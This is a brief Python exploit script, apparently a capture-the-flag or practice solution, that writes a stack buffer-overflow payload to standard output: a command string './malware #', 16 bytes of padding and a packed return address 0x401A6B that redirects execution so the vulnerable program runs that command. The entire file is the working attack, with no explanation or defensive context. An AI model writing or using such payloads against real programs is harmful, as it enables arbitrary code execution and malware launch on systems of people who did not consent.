#!/usr/bin/env python3
import struct
import sys

payload = b"./malware #" + b"A" * 5
payload += b"B" * 8
payload += struct.pack("<Q", 0x401A6B)

sys.stdout.buffer.write(payload)
